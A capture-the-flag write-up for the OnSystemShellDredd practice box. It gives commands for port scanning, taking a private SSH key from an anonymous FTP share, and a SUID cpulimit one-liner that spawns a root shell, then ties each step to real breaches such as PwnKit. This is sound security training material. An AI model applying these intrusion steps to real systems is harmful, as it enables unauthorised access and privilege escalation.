---
title: OnSystemShellDredd
parent: Boxes
---

# OnSystemShellDredd
{: .no_toc }

**Platform:** Proving Grounds Play · **OS:** Linux · **Difficulty:** Easy

A clean, classic chain: an FTP server that lets anyone in, a private SSH key left where that anyone can grab it, and a harmless-looking SUID binary that hands over root.

<details open markdown="block">
<summary>Contents</summary>
{: .text-delta }
1. TOC
{:toc}
</details>

---

{: .warning }
> This machine is a publicly available practice target (Proving Grounds Play / VulnHub). Everything here was done on a box I was authorised to attack. None of it belongs on a system you don't own or have permission to test.

## Recon

```bash
export TARGET=<target-ip>

# Full TCP port scan first — the SSH port is not where you'd expect
nmap -p- -sT -T4 -v --open $TARGET
# -> 21/tcp     open  ftp
# -> 61000/tcp  open  ssh

# Re-scan the open ports in depth
nmap -p 21,61000 -sC -sV $TARGET
```

Two things stand out: **FTP on 21 with anonymous login allowed**, and **SSH parked on 61000** instead of 22.

{: .lesson }
> SSH on a high, non-standard port is a recurring theme on these boxes. A quick `-p-` sweep catches it; a default scan of the top 1,000 ports would have missed 61000 entirely.

## Foothold

### Anonymous FTP → a private key

The FTP banner allows anonymous access, so log in with the user `anonymous` and a blank password:

```bash
ftp $TARGET
# Name: anonymous
# Password: (just press Enter)
```

Inside, enable hidden listings — the interesting content is in a **dotfile directory** that a plain `ls` hides:

```bash
ftp> ls -la          # reveals a hidden directory for the user "hannah"
ftp> cd .hannah
ftp> ls -la
ftp> get id_rsa      # hannah's private SSH key, left in the FTP root
ftp> bye
```

A private SSH key sitting in an anonymously-readable FTP share is the whole foothold.

### SSH in as hannah

```bash
chmod 600 id_rsa                        # SSH refuses a world-readable key
ssh -i id_rsa hannah@$TARGET -p 61000   # remember the non-standard port
```

Shell as **`hannah`**. Grab the user flag:

```bash
cat local.txt
```

{: .tip }
> Two habits pay off here: list hidden files everywhere (`ls -la` on FTP, not just `ls`), and `chmod 600` any key you download — OpenSSH rejects a key with loose permissions before it will even try it.

## Privilege escalation

Enumerate SUID binaries — files that run as their owner (often root) regardless of who launches them:

```bash
find / -perm -4000 -type f 2>/dev/null
# -> /usr/bin/cpulimit   (SUID root — this does not belong here)
```

`cpulimit` is a CPU-throttling tool, not something that normally carries the SUID bit. [GTFOBins](https://gtfobins.github.io/gtfobins/cpulimit/) documents exactly this case: when `cpulimit` is SUID, it can launch another program *with its elevated privileges intact*.

```bash
cpulimit -l 100 -f -- /bin/sh -p
```

- `-l 100` — a throttle value it just needs to run,
- `-f` — launch the target in the foreground,
- `-- /bin/sh -p` — the program to run; `-p` stops the shell from dropping privileges.

That returns a root shell:

```bash
id
# uid=1000(hannah) ... euid=0(root)
cat /root/proof.txt
```

**Rooted.**

{: .lesson }
> The SUID bit is the first thing to enumerate on a Linux box. The moment an unusual binary shows up SUID-root, check [GTFOBins](https://gtfobins.github.io/) before anything else — it turns "weird that this is SUID" into a one-line root in seconds.

## In the wild

The three steps on this box are three of the most common ways real systems get breached.

### Anonymous FTP: the FBI has warned about this exact thing

Leaving FTP in anonymous mode isn't a lab contrivance. In **March 2017** the FBI issued a [Private Industry Notification (PIN 170322-001)](https://www.bleepingcomputer.com/news/security/fbi-alert-urges-companies-to-secure-ftp-servers/) warning that criminals were actively targeting **anonymous-mode FTP servers at medical and dental practices** to steal protected health information and personal data — then using it to intimidate and blackmail the owners. The alert cited 2015 University of Michigan research finding **over one million FTP servers configured to allow anonymous access**. The box's "log in as anonymous and read what's there" is that, in miniature.

### Exposed private keys: left where the wrong person can read them

Downloading `hannah`'s `id_rsa` from a public share is the lab version of a problem that happens constantly in real life — private SSH keys committed to public Git repositories, left in world-readable backups, or baked into container images. It's common enough that GitHub, GitLab and others now run automatic secret-scanning and push-protection specifically to catch keys and tokens before they go public. A private key is a credential; wherever it lands, so does the access it grants.

### SUID binaries: the same class of bug as PwnKit

A SUID binary that can be coerced into running a shell is the exact pattern behind one of the most serious Linux bugs in recent memory: **PwnKit ([CVE-2021-4034](https://nvd.nist.gov/vuln/detail/CVE-2021-4034))**. The SUID-root `pkexec` program — installed by default on essentially **every major Linux distribution** — contained a flaw that had been *hiding in plain sight since 2009*. Any local user could abuse it to become root. A working public exploit appeared within about **three hours** of disclosure in January 2022. The recommended stop-gap before patching was telling: **remove the SUID bit** (`chmod 0755 /usr/bin/pkexec`) — the same bit that makes `cpulimit` dangerous on this box.

**Sources:** [FBI warns on anonymous FTP targeting (2017)](https://www.darkreading.com/cyberattacks-data-breaches/fbi-attackers-targeting-anonymous-ftp-servers-in-healthcare) · [PwnKit — CVE-2021-4034 (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2021-4034) · [Help Net Security — PwnKit analysis](https://www.helpnetsecurity.com/2022/01/26/cve-2021-4034/) · [GTFOBins — cpulimit](https://gtfobins.github.io/gtfobins/cpulimit/)

## Reflection

| What | Takeaway |
|:-----|:---------|
| Recon | `-p-` again — the service that mattered (SSH) was on a high port. |
| Foothold | Anonymous FTP + a stray private key = instant user access. `ls -la`, always. |
| Privesc | An out-of-place SUID binary → GTFOBins → root in one line. |

**What I'd do faster next time:** check SUID binaries (`find / -perm -4000`) the moment I land a shell, before any deeper enumeration — on easy Linux boxes it's often the whole privesc.
